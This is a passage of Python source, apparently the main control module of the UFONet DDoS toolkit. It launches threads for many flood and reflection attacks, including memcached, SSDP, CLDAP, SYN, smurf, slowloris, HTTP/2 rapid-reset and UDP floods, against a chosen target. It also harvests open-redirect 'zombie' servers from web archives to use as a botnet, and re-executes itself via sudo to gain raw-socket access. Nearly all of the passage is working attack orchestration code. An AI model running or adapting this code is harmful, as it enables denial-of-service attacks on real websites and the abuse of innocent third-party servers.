                            self.update_missions_stats()
                        except Exception:
                            if DEBUG:
                                traceback.print_exc()
                    _zombie_thread = threading.Thread(target=_zombie_run)
                    _zombie_thread.daemon = True
                    _zombie_thread.start()
                    _zombie_thread_started = True
                else:
                    self.banner()
                    print("\n[Error] [AI] No real zombies found in botnet/zombies.txt (all placeholders).")
                    print("[Info] [AI] Populate it harvesting: ./ufonet --harvest 'site.com'")
                    print("[Info] [AI] -> Skipping open-redirect attack; Extra Attack(s) (if any) will still run directly against the target.\n")
            except Exception:
                if DEBUG:
                    traceback.print_exc()
        if _mod_target:
            if not _extras_present:
                self.banner()
                print('='*55)
                print("[Info] [AI] Mod-only mode -> [-m " + str(_mod_target) + "]")
                print('='*55)
                print("[Error] [AI] No Extra(s) attack provided. -m requires at least one mod -> [Aborting!]\n")
                print("[Info] [AI] Example: python3 ufonet -m 'http://target.com' --loic 50 --memcached 50\n")
                print("[Info] [AI] For the full list: python3 ufonet --help\n")
                sys.exit(2)
        from core._botnet import load_botnet_file as _has_real_targets
        def _has_real(path):
            entries, empty, all_ph = _has_real_targets(path)
            return entries and not empty and not all_ph
        # check EUID + dispatch for v2.0 raw-socket attack mods (root required, target via -a or -m)
        _v2_raw = [
            ('memcached', options.memcached, 'MEMCACHED', MEMCACHED),
            ('chargen',   options.chargen,   'CHARGEN',   CHARGEN),
            ('cldap',     options.cldap,     'CLDAP',     CLDAP),
            ('ssdp',      options.ssdp,      'SSDP',      SSDP),
            ('qotd',      options.qotd,      'QOTD',      QOTD),
            ('tftp',      options.tftp,      'TFTP',      TFTP),
            ('wsdisco',   options.wsdisco,   'WSDISCO',   WSDISCO),
            ('coap',      options.coap,      'COAP',      COAP),
            ('mssql',     options.mssql,     'MSSQL',     MSSQL),
            ('middlebox', options.middlebox, 'MIDDLEBOX', MIDDLEBOX),
            ('finflood',  options.finflood,  'FINFLOOD',  FINFLOOD),
            ('sackpanic', options.sackpanic, 'SACKPANIC', SACKPANIC),
            ('getbulk',   options.getbulk,   'GETBULK',   GETBULK),
            ('arms',      options.arms,      'ARMS',      ARMS),
            ('plex',      options.plex,      'PLEX',      PLEX),
            ('netbios',   options.netbios,   'NETBIOS',   NETBIOS),
            ('ripv1',     options.ripv1,     'RIPV1',     RIPV1),
        ]
        for _flag, _val, _label, _ in _v2_raw:
            if _val:
                if self.checkeuid() != 0:
                    print("[Info] [AI] [Control] [" + _label + "] (--" + _flag + ") not started as root...\n")
                    try:
                        args = ['sudo', sys.executable] + sys.argv + [os.environ]
                        os.execlpe('sudo', *args)
                    except:
                        pass
        _v2_raw_files = {
            'memcached': 'botnet/memcached.txt', 'chargen': 'botnet/chargen.txt',
            'cldap': 'botnet/cldap.txt', 'ssdp': 'botnet/ssdp.txt',
            'qotd': 'botnet/qotd.txt', 'tftp': 'botnet/tftp.txt',
            'wsdisco': 'botnet/wsdisco.txt', 'coap': 'botnet/coap.txt',
            'mssql': 'botnet/mssql.txt', 'middlebox': 'botnet/middlebox.txt',
            'arms': 'botnet/arms.txt', 'plex': 'botnet/plex.txt',
            'netbios': 'botnet/netbios.txt', 'ripv1': 'botnet/ripv1.txt',
            'finflood': None,
            'sackpanic': None,
            'getbulk': 'botnet/snmp.txt',
        }
        _v2_threads = []
        for _flag, _val, _label, _cls in _v2_raw:
            if _val and _attack_target:
                try:
                    _rounds = int(_val)
                except Exception:
                    _rounds = 101
                if _rounds < 1:
                    _rounds = 101
                _file = _v2_raw_files.get(_flag)
                if _file and not _has_real(_file):
                    _mods_skipped.append(_flag)
                    continue
                _mods_fired.append(_flag)
                if not _banner_shown:
                    self.banner()
                    _banner_shown = True
                try:
                    _instance = _cls()
                except Exception as exc:
                    _mods_fired.remove(_flag)
                    _mods_skipped.append(_flag)
                    print("[Error] [AI] [" + _label + "] not started: " + str(exc))
                    continue
                _t = threading.Thread(target=_instance.attacking, args=(_attack_target, _rounds))
                _t.daemon = True
                _t.start()
                _v2_threads.append((_flag, _t))

        # v2.0 HTTP/TCP mods that do NOT need root (sockets, not raw)
        _v2_http = [
            ('rapidreset', options.rapidreset, 'RAPIDRESET', RAPIDRESET),
            ('slowread',   options.slowread,   'SLOWREAD',   SLOWREAD),
            ('goldeneye',  options.goldeneye,  'GOLDENEYE',  GOLDENEYE),
            ('rudy',       options.rudy,       'RUDY',      RUDY),
            ('pipeline',   options.pipeline,   'PIPELINE',  PIPELINE),
        ]
        for _flag, _val, _label, _cls in _v2_http:
            if _val and _attack_target:
                try:
                    _rounds = int(_val)
                except Exception:
                    _rounds = 101
                if _rounds < 1:
                    _rounds = 101
                if not _banner_shown:
                    self.banner()
                    _banner_shown = True
                try:
                    # The legacy count-based HTTP modules share the global
                    # TLS-verification and private-target policy.
                    try:
                        _instance = _cls(
                            strict_tls=not options.insecure_tls,
                            allow_private=options.allow_private,
                        )
                    except TypeError:
                        _instance = _cls()
                except Exception as exc:
                    _mods_skipped.append(_flag)
                    print("[Error] [AI] [" + _label + "] not started: " + str(exc))
                    continue
                if _label == 'GOLDENEYE':
                    _t = threading.Thread(target=_instance.attacking, args=(_attack_target, _rounds, options.proxy))
                else:
                    _t = threading.Thread(target=_instance.attacking, args=(_attack_target, _rounds))
                _t.daemon = True
                _t.start()
                _v2_threads.append((_flag, _t))
                _mods_fired.append(_flag)

        # Native duration-bounded HTTP attacks.  These modules are direct
        # Python ports and run entirely inside UFONet; there is no external
        # process, bridge, or framework integration.
        _native_specs = [
            (
                'http-flood',
                options.http_flood,
                lambda: HTTPFLOOD(
                    concurrency=options.http_workers,
                    timeout=options.http_timeout,
                    method=options.http_method,
                    keepalive=options.http_keepalive,
                    random_params=options.http_random_params,
                    strict_tls=not options.insecure_tls,
                    allow_private=options.allow_private,
                ),
            ),
            (
                'slow-headers',
                options.slow_headers,
                lambda: SLOWLORIS(
                    concurrency=options.http_workers,
                    timeout=options.http_timeout,
                    keepalive_interval=options.slow_headers_interval,
                    strict_tls=not options.insecure_tls,
                    allow_private=options.allow_private,
                ),
            ),
            (
                'slow-body',
                options.slow_body,
                lambda: RUDYSLOW(
                    concurrency=options.http_workers,
                    timeout=options.http_timeout,
                    content_length=options.slow_body_length,
                    byte_interval=options.slow_body_interval,
                    strict_tls=not options.insecure_tls,
                    allow_private=options.allow_private,
                ),
            ),
            (
                'http2-burst',
                options.http2_burst,
                lambda: HTTP2RAPID(
                    concurrency=options.http_workers,
                    timeout=options.http_timeout,
                    burst_size=options.http2_burst_size,
                    delay_ms=options.http2_burst_delay,
                    strict_tls=not options.insecure_tls,
                    allow_private=options.allow_private,
                ),
            ),
            (
                'telnet-iac',
                options.telnet_iac,
                lambda: TELNETIAC(
                    concurrency=options.net_workers,
                    timeout=options.net_timeout,
                    mode=options.telnet_iac_mode,
                    port=options.telnet_port,
                    allow_private=options.allow_private,
                ),
            ),
            (
                'udp-flood',
                options.udp_flood,
                lambda: UDPFLOOD(
                    concurrency=options.net_workers,
                    timeout=options.net_timeout,
                    payload_size=options.udp_payload_size,
                    allow_private=options.allow_private,
                ),
            ),
            (
                'tcp-connect',
                options.tcp_connect,
                lambda: TCPCONNECT(
                    concurrency=options.net_workers,
                    timeout=options.net_timeout,
                    hold_seconds=options.tcp_connect_hold,
                    connections_per_worker=options.tcp_connect_conns,
                    allow_private=options.allow_private,
                ),
            ),
        ]
        _native_duration = 0
        _native_failures = {}
        for _flag, _val, _factory in _native_specs:
            if _val is None or not _attack_target:
                continue
            try:
                _duration = int(_val)
            except (TypeError, ValueError):
                print("[Error] [AI] Invalid duration for --" + _flag + " -> [Skipping!]")
                continue
            if _duration < 1 or _duration > 3600:
                print("[Error] [AI] Duration for --" + _flag + " must be between 1 and 3600 seconds -> [Skipping!]")
                continue
            if not _banner_shown:
                self.banner()
                _banner_shown = True
            try:
                _instance = _factory()
            except Exception as exc:
                print("[Error] [AI] Could not prepare --" + _flag + ": " + str(exc))
                continue

            def _run_native(
                _attack_flag=_flag,
                _attack_instance=_instance,
                _attack_duration=_duration,
                _attack_target=_attack_target,
            ):
                try:
                    _attack_instance.attacking(_attack_target, _attack_duration)
                except Exception as exc:
                    _native_failures[_attack_flag] = type(exc).__name__ + ": " + str(exc)
                    print("[Error] [AI] --" + _attack_flag + " failed: " + type(exc).__name__ + ": " + str(exc))

            _t = threading.Thread(
                target=_run_native,
                name="UFONet-" + _flag,
            )
            _t.daemon = True
            _t.start()
            _v2_threads.append((_flag, _t))
            _mods_fired.append(_flag)
            _native_duration = max(_native_duration, _duration)

        _legacy_extras = [
            ('loic',     options.loic,     LOIC,     'http_with_proxy'),
            ('loris',    options.loris,    LORIS,    'http'),
            ('ufosyn',   options.ufosyn,   UFOSYN,   'raw_with_port'),
            ('spray',    options.spray,    SPRAY,    'raw_with_port'),
            ('smurf',    options.smurf,    SMURF,    'raw_with_port'),
            ('fraggle',  options.fraggle,  FRAGGLE,  'raw_with_port'),
            ('xmas',     options.xmas,     XMAS,     'raw_with_port'),
            ('ufoack',   options.ufoack,   UFOACK,   'raw_with_port'),
            ('uforst',   options.uforst,   UFORST,   'raw_with_port'),
            ('droper',   options.droper,   DROPER,   'raw_with_port'),
            ('overlap',  options.overlap,  OVERLAP,  'raw_with_port'),
            ('pinger',   options.pinger,   PINGER,   'raw_with_port'),
            ('ufoudp',   options.ufoudp,   UFOUDP,   'raw_with_port'),
            ('nuke',     options.nuke,     NUKE,     'raw_simple'),
            ('tachyon',  options.tachyon,  TACHYON,  'raw_simple'),
            ('monlist',  options.monlist,  MONLIST,  'raw_simple'),
            ('sniper',   options.sniper,   SNIPER,   'raw_simple'),
        ]
        _legacy_fired = False
        _legacy_threads = []
        _legacy_labels = []
        for _flag, _val, _cls, _kind in _legacy_extras:
            if not _val or not _attack_target:
                continue
            try:
                _rounds = int(_val)
            except Exception:
                _rounds = 101
            if _rounds < 1:
                _rounds = 101
            if not _legacy_fired:
                if not _banner_shown:
                    self.banner()
                    _banner_shown = True
                _legacy_fired = True
            try:
                # Legacy HTTP weapons share the global TLS-verification and
                # private-target policy; the raw-socket ones take no options.
                try:
                    _instance = _cls(
                        strict_tls=not options.insecure_tls,
                        allow_private=options.allow_private,
                    )
                except TypeError:
                    _instance = _cls()
            except Exception as exc:
                _mods_skipped.append(_flag)
                print("[Error] [AI] [" + _flag + "] not started: " + str(exc))
                continue
            if _kind == 'http_with_proxy':
                _t = threading.Thread(target=_instance.attacking, args=(_attack_target, _rounds, options.proxy))
            else:
                _t = threading.Thread(target=_instance.attacking, args=(_attack_target, _rounds))
            _t.daemon = True
            _t.start()
            _legacy_threads.append(_t)
            _legacy_labels.append(_flag)
            setattr(options, _flag, None)
        _all_threads = list(_v2_threads) + [(_legacy_labels[_i], _t) for _i, _t in enumerate(_legacy_threads)]
        # Duration-bounded native modules need their full run time plus a
        # bounded shutdown grace.  Legacy persistent modules retain their
        # historical 30-second window.
        _join_deadline = time.monotonic() + max(30, _native_duration + 15)
        for _flag, _t in _all_threads:
            _remaining = max(0.0, _join_deadline - time.monotonic())
            _t.join(timeout=_remaining)
        _still_alive = [_flag for _flag, _t in _all_threads if _t.is_alive()]
        _mods_done = [_flag for _flag, _t in _all_threads if not _t.is_alive()]
        if _mod_target:
            print("\n" + '='*55)
            print("[Info] [AI] Mod-only mode summary -> [-m " + str(_mod_target) + "]")
            print('='*55)
            print("[Info] [AI] target  : " + str(_mod_target))
            if _mods_fired:
                print("[Info] [AI] launched: " + ", ".join(_mods_fired))
            if _mods_done:
                print("[Info] [AI] done    : " + ", ".join(_mods_done))
            if _still_alive:
                print("[Info] [AI] running : " + ", ".join(_still_alive) + " -> [persistent connections; stopped after summary]")
            if _native_failures:
                print("[Info] [AI] failed  : " + ", ".join(sorted(_native_failures)))
            if _legacy_fired:
                _done = [l for l in _legacy_labels if l not in _still_alive]
                if _done:
                    print("[Info] [AI] legacy  : " + ", ".join(_done) + " -> [DONE]")
            if _mods_skipped:
                print("[Info] [AI] skipped : " + ", ".join(_mods_skipped) + " -> [no usable reflector list or missing optional dependency]")
            if not _mods_fired and not _legacy_fired:
                print("[Info] [AI] result  : no mod launched -> [check Extra(s) values and botnet/*.txt files]")
            print('='*55 + "\n")
            sys.stdout.flush()
            return
        if _zombie_thread_started:
            _zombie_thread.join(timeout=600)
            if _zombie_thread.is_alive():
                print("[Info] [AI] zombie attack still running (long-tail) -> [exiting after summary]")
            sys.stdout.flush()
            return
        if _legacy_fired and not (options.target or options.target_list or options.testall or options.testoffline or options.test or options.attackme or options.harvest):
            return

        # harvest [Zombies] (open-redirect) from web archives for a target domain
        if options.harvest or options.harvestloop:
            if options.harvestloop:
                self.harvest_loop()
            else:
                from core._harvest import harvest as _harvest_urls, load_params as _harvest_params
                try:
                    targets = [t.strip() for t in options.harvest.replace(',', ' ').split() if t.strip()]
                    params = _harvest_params()
                    engines = self.dork_engines()
                    zombies = []
                    for dom in targets:
                        print('='*44)
                        print("\n[AI] Harvesting 'zombies' (open-redirect) from web archives: " + dom + "\n")
                        print('='*44 + '\n')
                        cands = _harvest_urls(dom, params=params, log=lambda m: print(m), engines=engines)
                        print("\n[Info] [AI] " + str(len(cands)) + " candidate(s) from " + dom + "\n")
                        for c in cands:
                            if c not in zombies:
                                zombies.append(c)
                    f = open(self.zombies_file, 'r'); zz = f.read().splitlines(); f.close()
                    zombies_found = [z for z in zombies if z not in zz]
                    print('='*62)
                    print("\n- Victims found:", len(zombies_found), "\n")
                    print('='*62 + '\n')
                    if zombies_found:
                        if not self.options.forceyes:
                            reply = input("[AI] Do you want to check if NEW possible zombies are valid? (Y/n)\n")
                        else:
                            reply = "Y"
                        if reply not in ("n", "N"):
                            print("\n" + '='*44)
                            self.testing(zombies_found)
                        else:
                            print("[Info] [AI] NOT any NEW possible zombies found -> [Exiting!]\n")
                except Exception:
                    print("\n[Error] [AI] Something wrong harvesting!\n")
                    if DEBUG == True:
                        traceback.print_exc()

        # test web 'zombie' servers -> show statistics
        if options.test: 
            try:
                self.banner()
                zombies = self.extract_zombies()
                if not zombies:
                    return
                test = self.testing(zombies)
                self.update_missions_stats() # update mothership missions stats
            except Exception:
                print ("\n[Error] [AI] Something wrong testing!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # test XML-'rpc' pingback vulnerable servers -> update list
        if options.testrpc:
            try:
                self.banner()
                rpcs = self.extract_rpcs()
                if not rpcs:
                    return
                testrpc = self.testing_rpcs(rpcs)
                self.update_missions_stats() # update mothership missions stats
            except Exception:
                print ("\n[Error] [AI] Something wrong testing X-RPCs!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # check botnet searching for zombies offline
        if options.testoffline:
            try:
                self.banner()
                testbotnet = self.testing_offline()
                self.update_missions_stats() # update mothership missions stats
            except Exception:
                print ("\n[Error] [AI] Something wrong checking for offline [Zombies]!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # check ALL botnet status
        if options.testall:
            try:
                self.banner()
                test_all_botnet = self.testing_all()
                self.update_missions_stats() # update mothership missions stats
            except Exception:
                print ("\n[Error] [AI] Something wrong testing ALL botnet status!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # attack target -> exploit Open Redirect massively and conduct vulnerable servers to a single target
        if options.target:
            try:
                self.banner()
                from core._botnet import is_placeholder as _is_ph
                zombies = self.extract_zombies() or []
                zombies = [z for z in zombies if not _is_ph(z)]
                if not zombies:
                    print("\n[Error] [AI] No real zombies in botnet/zombies.txt (file empty or only placeholders).")
                    print("[Info] [AI] Populate it first: ./ufonet --harvest 'site.com'")
                    print("[Info] [AI] -> [Aborting!]\n")
                    sys.stdout.flush()
                    os._exit(0)
                options.target = self.parse_url_encoding(options.target) # parse for proper url encoding
                attack = self.attacking(zombies, options.target)
                self.update_missions_stats() # update mothership missions stats
                sys.stdout.flush()
                os._exit(0)
            except Exception:
                print ("\n[Error] [AI] Something wrong attacking!\n")
                if DEBUG == True:
                    traceback.print_exc()
                sys.stdout.flush()
                os._exit(1)

        # attack a list of targets -> exploit Open Redirect massively and conduct vulnerable servers to multiple targets
        if options.target_list:
            try:
                self.banner()
                zombies = self.extract_zombies()
                if not zombies:
                    return
                targets = self.extract_target_list()
                if not targets:
                    print("\n[Error] [AI] You haven't any valid [Target] to be extracted from: "+str(options.target_list)+" -> [Exiting!]\n")
                    return
                self.options.forceyes = True # force-yes ON!
                self.num_target_list = 0
                print("\n[AI] Checking integrity of targets...\n")
                for t in targets: # start of code block dedicated to: Guido van Rossum [23/12/2018]
                    if not t.startswith("http"): # discarded inmediately
                        print("[Info] [AI] [Control] " + str(t) + " -> [Discarding!]")
                        targets.remove(t) # ¿remove? invalid targets
                print("")
                c = 0
                for target in targets:
                    if target == "":
                        c = c + 1
                    else:
                        self.num_target_list = self.num_target_list + 1
                if c == len(targets):
                    print("\n[Error] [AI] You haven't any valid [Target] to be extracted from: "+str(options.target_list)+" -> [Exiting!]\n")
                    return # end of code block dedicated to: Guido van Rossum [23/12/2018]
                else:
                    for target in targets:
                        self.options.target = self.parse_url_encoding(target) # parse for proper url encoding
                        target = self.options.target
                        print('='*55 + "\n")
                        print("[Info] [AI] Aiming: " + str(target) + " -> [OK!]\n")
                        print("="*55)
                        attack = self.attacking(zombies, target)
                        self.update_missions_stats() # update mothership missions stats (each target counts)
            except Exception:
                print ("\n[Error] [AI] Something wrong attacking to multiple targets!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # inspect target -> inspect target's components sizes
        if options.inspect:
            try:
                self.banner()
                print("\n[AI] Inspecting target for local resources... to find the best place to attack... SSssh!\n")
                print('='*22 + '\n')
                self.instance = Inspector(self) # instance main class for inspection operations
                inspection = self.instance.inspecting(options.inspect)
                self.update_missions_stats() # update mothership missions stats
            except Exception as e:
                print ("\n[Error] [AI] Something wrong inspecting... Not any object found!\n")
                if DEBUG == True:
                    traceback.print_exc()
                return #sys.exit(2)

        # abduct target -> examine target's webserver configuration (banner grabbing, anti-ddos, etc.)
        if options.abduction:
            try:
                self.banner()
                print("\n[AI] Abducting target to extract interesting information... Be patient!\n")
                print('='*22 + '\n')
                self.instance = Abductor(self) # instance main class for abduction operations
                abduction = self.instance.abducting(options.abduction)
                self.update_missions_stats() # update mothership missions stats
            except Exception as e:
                print ("\n[Error] [AI] Something wrong abducting... Not any data stream found!\n")
                if DEBUG == True:
                    traceback.print_exc()
                return #sys.exit(2)

        # attack me -> exploit Open Redirect massively and connect all vulnerable servers to master for benchmarking
        if options.attackme:
            self.mothership_id = self.mothership_id[:25] # truncating anti-formats ;-)
            try:
                self.banner()
                print("\n[AI] Ordering [Zombies] to attack you for benchmarking ;-)\n")
                print("[Warning] You are going to reveal your real IP to [Zombies]!\n")
                if not self.options.forceyes:
                    update_reply = input("[AI] Do you want to continue? (Y/n)")
                else:
                    update_reply = "Y"
                if update_reply == "n" or update_reply == "N":
                    print("\n[Info] [AI] [Control] Aborting 'Attack-Me' test... -> [Exiting!]\n")
                    return
                self.mothership_hash = str(random.getrandbits(128)) # generating random evasion hash  
                print("\n[Info] Mothership ID: " + self.mothership_id + "\n[Info] RND: " + self.mothership_hash)
                print("\n[AI] Checking NAT/IP configuration:\n")
                nat = self.check_nat()
                f = open("alien", "w") # generate random alien worker
                f.write(str(self.mothership_hash))
                f.close()
                if self.nat_error_flag == "ON":
                    return
                zombies = self.extract_zombies()
                if not zombies:
                    return
                attackme = self.attackme(zombies)
                self.update_missions_stats() # update mothership missions stats
            except Exception as e:
                print ("\n[Error] [AI] Something wrong redirecting [Zombies] against you...\n")
                if DEBUG == True:
                    traceback.print_exc()
                return #sys.exit(2)

        # check/update for latest stable version
        if options.update:
            self.banner()
            try:
                print("\n[AI] Trying to update automatically to the latest stable version\n")
                Updater() 
            except:
                print("Not any .git repository found!\n")
                print("="*30)
                print("\nTo have working this feature, you should clone UFONet with:\n")
                print("$ git clone %s" % self.GIT_REPOSITORY)
                print("\nAlso you can try this other mirror:\n")
                print("$ git clone %s" % self.GIT_REPOSITORY2 + "\n")

        # launch GUI/Web interface
        if options.web:
            self.create_web_interface()
            return

    # starting new zombie thread
    def connect_zombies(self, zombie):
        max_alive = (self.options.threads or 5) + 50
        while (threading.active_count() - self.herd.living) >= max_alive:
            time.sleep(0.05)
        z=Zombie(self, zombie)
        t = threading.Thread(target=z.connect, name=zombie)
        t.start()

    # single connection handling
    def connect_zombie(self, zombie):
        z=Zombie(self,zombie)
        return z.connect()

    def extract_proxy(self, proxy):
        sep = ":"
        proxy_ip = proxy.rsplit(sep, 1)[0]
        if proxy_ip.startswith('http://'):
            proxy_ip = proxy_ip.replace('http://', '')
        elif proxy_ip.startswith('https://'):
            proxy_ip = proxy_ip.replace('https://', '')
        if proxy_ip == '127.0.0.1': # working by using 'localhost' as http proxy (privoxy, ...)
            proxy_ip = 'localhost'
        proxy_port = proxy.rsplit(sep, 1)[1]
        proxy_url = proxy_ip + ":" + proxy_port # ex: localhost:8118
        return proxy_url

    def proxy_transport(self, proxy):
        proxy_url = self.extract_proxy(proxy)
        proxy = urllib.request.ProxyHandler({'https': proxy_url})
        opener = urllib.request.build_opener(proxy)
        urllib.request.install_opener(opener)

    def check_mothership_chargo(self):
        f = open(self.zombies_file)
        self.zombies = f.readlines()
        self.zombies = [zombie.replace('\n', '') for zombie in self.zombies]
        self.list_zombies = []
        for zombie in self.zombies:
            t = urlparse(zombie)
            name_zombie = t.netloc
            if name_zombie == "":
                name_zombie = zombie
            self.list_zombies.append(name_zombie)
        self.num_zombies = str(len(self.zombies))
        f.close()
        f = open(self.aliens_file)
        self.aliens = f.readlines()
        self.aliens = [alien.replace('\n', '') for alien in self.aliens]
        self.list_aliens = []
        for alien in self.aliens:
            t = urlparse(alien)
            name_alien = t.netloc
            if name_alien == "":
                name_alien = alien
            self.list_aliens.append(name_alien)
        self.num_aliens = str(len(self.aliens))
        f.close()
        f = open(self.droids_file)
        self.droids = f.readlines()
        self.droids = [droid.replace('\n', '') for droid in self.droids]
        self.list_droids = []
        for droid in self.droids:
            t = urlparse(droid)
            name_droid = t.netloc
            if name_droid == "":
                name_droid = droid
            self.list_droids.append(name_droid)
        self.num_droids = str(len(self.droids))
        f.close()
        f = open(self.ucavs_file)
        self.ucavs = f.readlines()
        self.ucavs = [ucav.replace('\n', '') for ucav in self.ucavs]
        self.list_ucavs = []
        for ucav in self.ucavs:
            t = urlparse(ucav)
            name_ucav = t.netloc
            if name_ucav == "":
                name_ucav = ucav
            self.list_ucavs.append(name_ucav)
        self.num_ucavs = str(len(self.ucavs))
        f.close()
        f = open(self.rpcs_file)
        self.rpcs = f.readlines()
        self.rpcs = [rpc.replace('\n', '') for rpc in self.rpcs]
        self.list_rpcs = []
        for rpc in self.rpcs:
            t = urlparse(rpc)
            name_rpc = t.netloc
            if name_rpc == "":
                name_rpc = rpc
            self.list_rpcs.append(name_rpc)
        self.num_rpcs = str(len(self.rpcs))
        f.close()
        f = open(self.dnss_file)
        self.dnss = f.readlines()
        self.dnss = [dns.replace('\n', '') for dns in self.dnss]
        self.list_dnss = []
        for dns in self.dnss:
            t = urlparse(dns)
            name_dns = t.netloc
            if name_dns == "":
                name_dns = dns
            self.list_dnss.append(name_dns)
        self.num_dnss = str(len(self.dnss))
        f.close()
        f = open(self.ntps_file)
        self.ntps = f.readlines()
        self.ntps = [ntp.replace('\n', '') for ntp in self.ntps]
        self.list_ntps = []
        for ntp in self.ntps:
            t = urlparse(ntp)
            name_ntp = t.netloc
            if name_ntp == "":
                name_ntp = ntp
            self.list_ntps.append(name_ntp)
        self.num_ntps = str(len(self.ntps))
        f.close()
        f = open(self.snmps_file)
        self.snmps = f.readlines()
        self.snmps = [snmp.replace('\n', '') for snmp in self.snmps]
        self.list_snmps = []
        for snmp in self.snmps:
            t = urlparse(snmp)
            name_snmp = t.netloc
            if name_snmp == "":
                name_snmp = snmp
            self.list_snmps.append(name_snmp)
        self.num_snmps = str(len(self.snmps))
        f.close()
        self.total_botnet = str(int(self.num_zombies) + int(self.num_aliens) + int(self.num_droids) + int(self.num_ucavs) + int(self.num_rpcs) + int(self.num_dnss) + int(self.num_ntps) + int(self.num_snmps))
        return self.total_botnet

    def update_flying_stats(self):
        data = None
        if os.path.exists(self.mothership_stats_file):
            try:
                with open(self.mothership_stats_file, "r") as stats_json_file:
                    data = json.load(stats_json_file)
            except (ValueError, OSError):
                data = None
        if not isinstance(data, dict):
            data = {"flying": "0", "missions": "0", "scanner": "0", "transferred": "0", "max_chargo": "0", "completed": "0", "loic": "0", "loris": "0", "ufosyn": "0", "spray": "0", "smurf": "0", "fraggle": "0", "xmas": "0", "ufoack": "0", "uforst": "0", "droper": "0", "overlap": "0", "pinger": "0", "ufoudp": "0", "nuke": "0", "tachyon": "0", "monlist": "0", "sniper": "0", "crashed": "0"}
            with open(self.mothership_stats_file, "w") as f:
                json.dump(data, f, indent=4)
        aflying = data["flying"]
        aflying = str(int(aflying) + 1) # add new flying time
        data["flying"] = aflying
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_mothership_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        acompleted = data["completed"]
        acompleted = str(int(acompleted) + 1) # add new completed attack
        data["completed"] = acompleted
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_targets_crashed(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        tcrashed = data["crashed"]
        tcrashed = str(int(tcrashed) + 1) # add new crashed target
        data["crashed"] = tcrashed
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_missions_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        missions = data["missions"]
        missions = str(int(missions) + 1) # add new mission target
        data["missions"] = missions
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_scanner_stats(self, num):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        scanner = data["scanner"]
        scanner = str(int(scanner) + int(num)) # add new zombies found by dorking to mothership stats
        data["scanner"] = scanner
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_max_chargo(self, chargo):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        amax_chargo = data["max_chargo"]
        if int(chargo) > int(amax_chargo): # new max chargo found
            amax_chargo = chargo # add new max chargo
        else:
            amax_chargo = data["max_chargo"]
        data["max_chargo"] = amax_chargo
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_loic_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        aloic = data["loic"]
        aloic = str(int(aloic) + 1) # add new loic attack to recorded stats
        self.total_loic = self.total_loic + 1 # add new loic attack to session stats
        data["loic"] = aloic
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_loris_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        aloris = data["loris"]
        aloris = str(int(aloris) + 1) # add new loris attack to recorded stats
        self.total_loris = self.total_loris + 1 # add new loris attack to session stats
        data["loris"] = aloris
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_ufosyn_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        aufosyn = data["ufosyn"]
        aufosyn = str(int(aufosyn) + 1) # add new ufosyn attack to recorded stats
        self.total_syn = self.total_syn + 1 # add new ufosyn attack to session stats
        data["ufosyn"] = aufosyn
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_spray_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        aspray = data["spray"]
        aspray = str(int(aspray) + 1) # add new spray attack to recorded stats
        self.total_spray = self.total_spray + 1 # add new spray attack to session stats
        data["spray"] = aspray
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_smurf_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        asmurf = data["smurf"]
        asmurf = str(int(asmurf) + 1) # add new smurf attack to recorded stats
        self.total_smurf = self.total_smurf + 1 # add new smurf attack to session stats
        data["smurf"] = asmurf
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_fraggle_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        afraggle = data["fraggle"]
        afraggle = str(int(afraggle) + 1) # add new fraggle attack to recorded stats
        self.total_fraggle = self.total_fraggle + 1 # add new fraggle attack to session stats
        data["fraggle"] = afraggle
        stats_json_file = open(self.mothership_stats_file, "w+")
        stats_json_file.write(json.dumps(data))
        stats_json_file.close()

    def update_xmas_stats(self):
        stats_json_file = open(self.mothership_stats_file, "r")
        data = json.load(stats_json_file)
        stats_json_file.close()
        axmas = data["xmas"]
        axmas = str(int(axmas) + 1) # add new xmas attack to recorded stats
        self.total_xmas = self.total_xmas + 1 # add new xmas attack to session stats
        data["xmas"] = axmas
        stats_json_file = open(self.mothership_stats_file, "w+")
